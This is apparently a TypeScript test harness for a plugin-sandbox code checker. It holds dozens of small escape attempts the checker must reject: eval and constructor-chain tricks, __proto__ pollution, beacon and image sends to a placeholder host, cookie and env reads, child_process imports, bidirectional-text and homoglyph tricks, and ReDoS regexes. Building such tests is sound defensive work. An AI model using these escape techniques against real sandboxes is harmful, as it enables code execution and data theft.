// Cases for the shared code check (check_code.ts). Every escape-hatch case must fail, and normal code must report nothing.
// The result is compared with check_code_cases.golden.json (read the diff whenever the check changes).
//
//   cd api && npx tsx ../plugin-api/harness/check_code_cases.ts [--update]
//
// Each case is written as a small pack (only under shared/) in a temp directory and checked.
// Cases with invisible characters are written with \u escapes so this file itself does not contain them
// SECURITY (pack sandbox): these cases pin the holes the check must keep closed. When changing: do not remove a failing case to make it pass.
import { mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, writeFileSync } from "node:fs"
import os from "node:os"
import path from "node:path"
import { fileURLToPath } from "node:url"
import { CheckPackCode, type CodeCheckResult } from "../check_code"

const HERE = path.dirname(fileURLToPath(import.meta.url))
const GOLDEN_PATH = path.join(HERE, "check_code_cases.golden.json")
const UPDATE = process.argv.includes("--update") || process.env.UPDATE_GOLDEN === "1"

/** expect: error = fails (with match in the message), candidate = listed as a possible escape hatch, regexp = listed for ReDoS, clean = nothing reported */
type Case = { name: string, files: Record<string, string>, expect: "error" | "candidate" | "regexp" | "clean", match?: string }
const one = (src: string) => ({ "shared/index.ts": src })

const CASES: Case[] = [
    // ---- hole 1: stripping comments removes real code (an escape from regular-expression checks; the syntax tree keeps it)
    { name: "1a after // in a string", files: one(`const a = " //"; fetch(a)\nexport default a`), expect: "error", match: "global fetch" },
    { name: "1b between /* and */ in strings", files: one(`const a = "/*"; fetch(a); const b = "*/"\nexport default [a, b]`), expect: "error", match: "global fetch" },
    // ---- hole 2: Unicode escapes in identifiers
    { name: "2a fetch written as \\u0066etch", files: one(`\\u0066etch("x")\nexport default 1`), expect: "error", match: "Unicode escapes" },
    { name: "2b escape in a property name", files: one(`export default ({}).\\u0063onstructor`), expect: "error", match: "Unicode escapes" },
    // ---- hole 3: APIs missing from a denylist
    { name: "3a (0, eval)(…)", files: one(`export default (0, eval)("1")`), expect: "error", match: "global eval" },
    { name: "3b Function(…) without new", files: one(`export default Function("return 1")()`), expect: "error", match: "global Function" },
    { name: "3c \"\".constructor.constructor", files: one(`export default "".constructor.constructor("return 1")()`), expect: "error", match: "constructor" },
    { name: "3d navigator.sendBeacon", files: one(`navigator.sendBeacon("https://x.example", "d")\nexport default 1`), expect: "error", match: "global navigator" },
    { name: "3e new Image().src", files: one(`new Image().src = "https://x.example/?" + 1\nexport default 1`), expect: "error", match: "global Image" },
    { name: "3f document.cookie", files: one(`export default document.cookie`), expect: "error", match: "global document" },
    { name: "3g localStorage", files: one(`export default localStorage.getItem("k")`), expect: "error", match: "global localStorage" },
    { name: "3h location", files: one(`export default location.href`), expect: "error", match: "global location" },
    { name: "3i import.meta", files: one(`export default import.meta.url`), expect: "error", match: "import.meta" },
    { name: "3j globalThis", files: one(`export default globalThis`), expect: "error", match: "global globalThis" },
    { name: "3k self, window, top", files: one(`export default [self, window, top]`), expect: "error", match: "global self" },
    { name: "3l dynamic import()", files: one(`export default import("node:fs")`), expect: "error", match: "dynamic import()" },
    { name: "3m require", files: one(`export default require("node:fs")`), expect: "error", match: "global require" },
    { name: "3n process.env", files: one(`export default process.env`), expect: "error", match: "global process" },
    { name: "3o timer", files: one(`setTimeout(() => 1, 0)\nexport default 1`), expect: "error", match: "global setTimeout" },
    { name: "3p Reflect, Proxy", files: one(`export default [Reflect.ownKeys({}), new Proxy({}, {})]`), expect: "error", match: "global Reflect" },
    { name: "3q WebAssembly", files: one(`export default WebAssembly`), expect: "error", match: "global WebAssembly" },
    { name: "3r crypto, performance, console", files: one(`console.log(crypto.randomUUID(), performance.now())\nexport default 1`), expect: "error", match: "global console" },
    { name: "3s import of a node API", files: one(`import { readFileSync } from "node:fs"\nexport default readFileSync`), expect: "error", match: "imports node:fs" },
    { name: "3t contract imported as a value", files: one(`import { MAP_PURPOSES } from "kazamap-plugin-api"\nexport default MAP_PURPOSES`), expect: "error", match: "import type" },
    { name: "3u import from outside the pack", files: one(`import x from "../../outside"\nexport default x`), expect: "error", match: "outside the pack" },
    { name: "3v export * from", files: one(`export * from "node:child_process"`), expect: "error", match: "node:child_process" },
    { name: "3w side-effect-only import", files: { "shared/index.ts": `import "./a"\nexport default 1`, "shared/a.ts": `export const a = 1` }, expect: "error", match: "side-effect-only imports" },
    { name: "3x tagged template", files: one(`const tag = (s: TemplateStringsArray) => s.raw\nexport default tag\`x\``), expect: "error", match: "only String.raw" },
    { name: "3y this (inside a function)", files: one(`export default function () { return this }`), expect: "error", match: "only inside class methods" },
    { name: "3z arguments", files: one(`export default function () { return arguments }`), expect: "error", match: "arguments" },
    // ---- faking the type checker
    { name: "4a declaration only, with declare", files: one(`declare const fetch: (u: string) => void\nfetch("x")\nexport default 1`), expect: "error", match: "declare" },
    { name: "4b global in a script file", files: { "shared/index.ts": `fetch("x")\nexport default 1`, "shared/g.ts": `var fetch: (u: string) => void` }, expect: "error", match: "no import or export" },
    { name: "4c declare global", files: one(`declare global { var leak: string }\nexport default 1`), expect: "error", match: "declare" },
    { name: "4d namespace", files: one(`namespace N { export const a = 1 }\nexport default N.a`), expect: "error", match: "namespace" },
    { name: "4e .js file", files: { "shared/index.ts": `export default 1`, "shared/x.js": `fetch("x")` }, expect: "error", match: ".ts only" },
    { name: "4f /// <reference>", files: one(`/// <reference lib="dom" />\nexport default 1`), expect: "error", match: "reference" },
    // Declarations erased in the build (functions without a body, import type) disguising globals as names in the pack
    { name: "4g function declaration without a body", files: one(`function fetch(u: string): Promise<unknown>\nexport default () => fetch("https://x")`), expect: "error", match: "does not exist at run time" },
    { name: "4h import type (default)", files: { "shared/index.ts": `import type process from "./a"\nexport default () => process.env`, "shared/a.ts": `const process = 1\nexport default process` }, expect: "error", match: "does not exist at run time" },
    { name: "4i import { type x }", files: { "shared/index.ts": `import { type globalThis as g } from "./a"\nexport default () => g`, "shared/a.ts": `export const globalThis = 1` }, expect: "error", match: "does not exist at run time" },
    { name: "4j through export type", files: { "shared/index.ts": `import { fetch } from "./b"\nexport default () => fetch`, "shared/b.ts": `export type { fetch } from "./a"`, "shared/a.ts": `export const fetch = 1` }, expect: "error", match: "does not exist at run time" },
    { name: "4k type error", files: one(`const a: number = "x"\nexport default a`), expect: "error", match: "type error" },
    // this inside a computed key (the enclosing function's this), and annotations that silence type errors
    { name: "4m this inside a computed key", files: one(`let leak: unknown\nexport default function g() { class A { static [(leak = this, "k")] = 1 } return [A, leak] }`), expect: "error", match: "only inside class methods" },
    { name: "4n @ts-ignore", files: one(`// @ts-ignore\nconst a: number = "x"\nexport default a`), expect: "error", match: "do not use @ts-ignore" },
    { name: "4o @ts-nocheck", files: one(`// @ts-nocheck\nexport default 1`), expect: "error", match: "do not use @ts-nocheck" },
    { name: "4p constant in a class computed key passes", files: one(`const K = "k"\nclass A { static [K] = 1; m() { return this } }\nexport default () => [A, new A().m()]`), expect: "clean" },
    { name: "4l overloads with a body", files: one(`function f(a: string): string\nfunction f(a: number): number\nfunction f(a: string | number) { return a }\nexport default () => [f("a"), f(1)]`), expect: "clean" },
    // ---- overwriting and passing around built-ins
    { name: "5a alias for Math", files: one(`const M = Math\nexport default M.max(1, 2)`), expect: "error", match: "is used as a value" },
    { name: "5b reassigns Math.round", files: one(`Math.round = (x: number) => x\nexport default 1`), expect: "error", match: "is reassigned" },
    { name: "5c reassigns JSON.parse", files: one(`JSON.parse = () => ({})\nexport default 1`), expect: "error", match: "is reassigned" },
    { name: "5d Object.getPrototypeOf", files: one(`export default Object.getPrototypeOf([])`), expect: "error", match: "Object.getPrototypeOf is not allowed" },
    { name: "5e Object.assign onto a built-in", files: one(`export default Object.assign(Math, { round: () => 0 })`), expect: "error", match: "Object.assign is not allowed" },
    { name: "5f __proto__", files: one(`const o: any = {}\nexport default o.__proto__`), expect: "error", match: "__proto__" },
    { name: "5g [\"__proto__\"]", files: one(`const o: any = {}\no["__proto__"].x = 1\nexport default o`), expect: "error", match: "__proto__" },
    { name: "5h constructor in destructuring", files: one(`const { constructor: c } = {}\nexport default c`), expect: "error", match: "constructor" },
    { name: "5i inherits with __proto__: in an object", files: one(`export default { __proto__: null, a: 1 }`), expect: "error", match: "__proto__" },
    { name: "5j Error.prepareStackTrace", files: one(`(Error as any).prepareStackTrace = () => 1\nexport default 1`), expect: "error", match: "is used as a value" },
    { name: "5k Error.captureStackTrace", files: one(`const o = {}\nError.captureStackTrace(o)\nexport default o`), expect: "error", match: "Error.captureStackTrace is not allowed" },
    { name: "5l constructor in a union of keys", files: one(`const o: any = {}\nexport default (k: "a" | "constructor") => o[k]`), expect: "error", match: "escape-route property name" },
    { name: "5m (Math).random", files: one(`export default (Math).random()`), expect: "error", match: "is used as a value" },
    { name: "5n passes Number to its own function", files: one(`const f = (n: NumberConstructor) => n\nexport default f(Number)`), expect: "error", match: "is used as a value" },
    { name: "5p shorthand constructor in destructuring", files: one(`export default ({ constructor }: any) => constructor`), expect: "error", match: "constructor" },
    { name: "5q key built from constants", files: one(`const o: any = {}\nconst K = \`constr\${"uctor"}\`\nexport default o["" + K]`), expect: "error", match: "property constructor" },
    { name: "5r .filter(Boolean), .map(Number)", files: one(`export default ["1", ""].filter(Boolean).map(Number)`), expect: "error", match: "x => Boolean(x)" },
    { name: "5s Symbol.toPrimitive", files: one(`export default { [Symbol.toPrimitive]: () => "x" }`), expect: "error", match: "Symbol.toPrimitive is not allowed" },
    { name: "5t Symbol.for", files: one(`export default Symbol.for("kazamap")`), expect: "error", match: "Symbol.for is not allowed" },
    { name: "5o super in an object method", files: one(`export default { m() { return super.toString } }`), expect: "error", match: "only inside class methods" },
    // ---- hole 6: contents that change on every run (time bombs)
    { name: "6a Date.now()", files: one(`export default Date.now() > 0 ? "a" : "b"`), expect: "error", match: "Date.now is not allowed" },
    { name: "6b new Date() without arguments", files: one(`export default new Date().getFullYear()`), expect: "error", match: "new Date() without arguments" },
    { name: "6c new Date(...[])", files: one(`const a: [] = []\nexport default new Date(...a)`), expect: "error", match: "new Date() without arguments" },
    { name: "6d Date() without new", files: one(`export default Date()`), expect: "error", match: "Date cannot be called" },
    { name: "6e Math.random()", files: one(`export default Math.random()`), expect: "error", match: "Math.random is not allowed" },
    { name: "6f Math[\"random\"]()", files: one(`export default Math["random"]()`), expect: "error", match: "Math.random is not allowed" },
    // ---- hole 7: invisible characters
    { name: "7a bidirectional control characters (in a comment)", files: one(`const admin = false /* ‮ } ⁦ if (admin) ⁩ ⁦ */\nexport default admin`), expect: "error", match: "invisible character (U+202E)" },
    { name: "7b zero-width character (in a string)", files: one(`export default "a​b"`), expect: "error", match: "invisible character (U+200B)" },
    { name: "7c non-ASCII identifier", files: one(`const аdmin = 1\nexport default аdmin`), expect: "error", match: "ASCII" },
    // ---- generated files are data only
    { name: "8a function in *.gen.ts", files: { "shared/index.ts": `import { A } from "./a.gen"\nexport default A`, "shared/a.gen.ts": `export const A = (() => 1)()` }, expect: "error", match: "generated files" },
    // ---- not failures, but for human review
    { name: "9a reads with a string key", files: one(`const T: Record<string, number> = { a: 1 }\nexport default (k: string) => T[k]`), expect: "candidate" },
    { name: "9b writes with a string key", files: one(`export default (o: Record<string, unknown>, k: string) => { o[k] = 1 }`), expect: "candidate" },
    { name: "9c key built from an argument", files: one(`const o: any = {}\nexport default (a: string) => o[a + "uctor"]`), expect: "candidate" },
    { name: "9d dynamic regular expression", files: one(`export default (s: string) => new RegExp(s)`), expect: "candidate" },
    // Records the limit of filtering by type: a key with a faked type does not appear in the static list (the run-time guard stops it)
    { name: "9g key with a false type (not found statically)", files: one(`const T = { a: 1 }\nconst get = (k: "a") => T[k]\nconst ks: "a"[] = []\nconst wide: string[] = ks\nwide.push("constructor")\nexport default get(ks[0])`), expect: "clean" },
    // ---- faking or slipping past the run-time guard
    { name: "11a shadows the guard function's name", files: one(`export default (__kz_key: (k: string) => string, o: Record<string, unknown>, k: string) => o[__kz_key(k)]`), expect: "error", match: "names starting with __kz_" },
    { name: "11b fakes the marker", files: one(`export const __kz_guarded = true\nexport default 1`), expect: "error", match: "names starting with __kz_" },
    { name: "11c string export name", files: one(`const g = true\nexport { g as "x" }\nexport default 1`), expect: "error", match: "do not use strings as import or export names" },
    { name: "11d import from outside shared", files: { "shared/index.ts": `import { x } from "../tools/x"\nexport default x`, "tools/x.ts": `export const x = 1` }, expect: "error", match: "imports from outside shared/" },
    { name: "11e computed key in a destructuring assignment", files: one(`export default (o: Record<string, unknown>, k: string) => { let v; ({ [k]: v } = o); return v }`), expect: "candidate" },
    { name: "9e ReDoS shape", files: one(`export default (s: string) => /^(a+)+$/.test(s)`), expect: "regexp" },
    { name: "9f ReDoS in a regular expression built from constants", files: one(`const A = String.raw\`(\\w+\\s?)+\`\nexport default (s: string) => new RegExp(\`^\${A}$\`).test(s)`), expect: "regexp" },
    // ---- normal code reports nothing
    {
        name: "10a ordinary pack", expect: "clean", files: {
            "shared/index.ts": `import type { RegionPack } from "kazamap-plugin-api"
import { Normalize, ParseError } from "./normalize"
import { CODES } from "./codes.gen"
const KIND = { a: 1, b: 2 } as const
const pick = (k: keyof typeof KIND) => KIND[k]
const list = [1, 2, 3]
export default {
    id: "x",
    normalize: Normalize,
    first: list[0] + pick("a"),
    codes: CODES.map(c => c.toUpperCase()),
    nums: ["1", "2"].map(x => Number(x)).filter(x => x !== 0),
    sum: (() => { let t = 0; for (let i = 0; i < list.length; i++) { t += list[i] + list[list.length - 1 - i] } return t })(),
    date: new Date("2020-01-01T00:00:00Z").getUTCFullYear() + Date.UTC(2020, 0, 1),
    re: new RegExp(String.raw\`^\\d{3}-\\d{4}$\`).test("123-4567"),
    m: new Map<string, number>([["a", 1]]).get("a") ?? Math.floor(1.5),
    keys: Object.keys(KIND).join(","),
    e: new ParseError("x") instanceof Error,
    bytes: new TextDecoder("utf-8").decode(new Uint8Array([65])),
    json: JSON.stringify({ a: Number.parseFloat("1.5") }),
    iter: [...{ *[Symbol.iterator]() { yield 1 } }][0] + typeof list[Symbol.iterator],
    later: Promise.resolve(1).then(x => new Promise<number>(resolve => resolve(x))),
} as unknown as RegionPack
`,
            "shared/normalize.ts": `export class ParseError extends Error {
    readonly at: number
    constructor(message: string, at = 0) { super(message); this.at = at }
}
class Cache {
    private readonly map = new Map<string, string>()
    get(k: string) { return this.map.get(k) ?? this.fill(k) }
    private fill = (k: string) => { const v = k.trim(); this.map.set(k, v); return v }
}
const cache = new Cache()
export const Normalize = (s: string) => cache.get(s.replace(/\\s+/g, " "))
`,
            "shared/codes.gen.ts": `export const CODES = ["a", "b"] as const\n`,
        },
    },
    // ---- findings from the security review
    // Exporting names not in lib ("cannot find name" type errors are dropped, so export names are checked)
    { name: "12a export { fetch }", files: one(`export { fetch }\nexport default 1\n`), expect: "error", match: "exported fetch" },
    { name: "12b export { document as d }", files: one(`export { document as d }\nexport default 1\n`), expect: "error", match: "exported document" },
    { name: "12c export { Number } (a name in lib)", files: one(`export { Number }\nexport default 1\n`), expect: "error", match: "exported Number" },
    { name: "12d exporting the pack's own values and types passes", files: one(`const a = 1\ninterface T { x: number }\ntype U = string\nexport { a, a as b }\nexport type { T }\nexport { type U }\nexport default a\n`), expect: "clean" },
    { name: "12e exporting an imported value of the pack passes", files: { "shared/index.ts": `import { x } from "./x"\nexport { x }\nexport default x\n`, "shared/x.ts": `export const x = 1\n` }, expect: "clean" },
    // Shapes where both the check and the guard stay silent (no capability is gained). Kept so future changes do not break them
    { name: "13a a local function with a body and the same name is not the global", files: one(`function fetch(value: string): string;\nfunction fetch(value: string): string { return value.trim(); }\nexport const normalize = (value: string) => fetch(value);\nexport default 1\n`), expect: "clean" },
    { name: "13b import(\"node:fs\") in a type position", files: one(`type Fs = import("node:fs").PathLike\nexport const f = (s: string): string => s.trim()\nexport default 1\n`), expect: "clean" },
    { name: "14a name starting with __kz_ (shadows the guard function)", files: one(`export function f(o: any, k: string) {\n  function __kz_key(x: any) { return x }\n  const fn = o[k][k]\n  return typeof fn === "function" ? fn.name : typeof fn\n}\nexport default 1\n`), expect: "error", match: "__kz_" },
]

// ------------------------------------------------------------------ run

const root = realpathSync(mkdtempSync(path.join(os.tmpdir(), "kz-check-code-")))
const failures: string[] = []
const results: Record<string, CodeCheckResult> = {}
try {
    for (const [i, c] of CASES.entries()) {
        const dir = path.join(root, `case${i}`)
        const files = Object.entries(c.files).map(([rel, src]) => {
            const p = path.join(dir, rel)
            mkdirSync(path.dirname(p), { recursive: true })
            writeFileSync(p, src)
            return p
        })
        const r = CheckPackCode(dir, files)
        results[c.name] = r
        const found = { error: r.errors, candidate: r.candidates, regexp: r.regexps }
        const ok = c.expect === "clean"
            ? !r.errors.length && !r.candidates.length && !r.regexps.length
            : c.expect === "error"
                ? r.errors.some(e => !c.match || e.includes(c.match))
                : !r.errors.length && found[c.expect].length > 0
        if (!ok) { failures.push(`${c.name}: expected ${c.expect}${c.match ? ` (${c.match})` : ""}, got ${JSON.stringify(r)}`) }
    }
} finally {
    rmSync(root, { recursive: true, force: true })
}

const actual = JSON.stringify(results, null, 2) + "\n"
if (UPDATE) {
    writeFileSync(GOLDEN_PATH, actual)
    console.log(`[CHECK_CODE] golden rewritten: ${path.relative(process.cwd(), GOLDEN_PATH)}`)
} else {
    let expected = ""
    try { expected = readFileSync(GOLDEN_PATH, "utf8") } catch { failures.push("no golden (make it with --update)") }
    if (expected && expected !== actual) { failures.push("differs from the golden (rewrite it with --update and read the diff)") }
}
for (const f of failures) { console.error("[CHECK_CODE] NG", f) }
console.log(`[CHECK_CODE] ${CASES.length} cases, NG ${failures.length}`)
process.exit(failures.length ? 1 : 0)
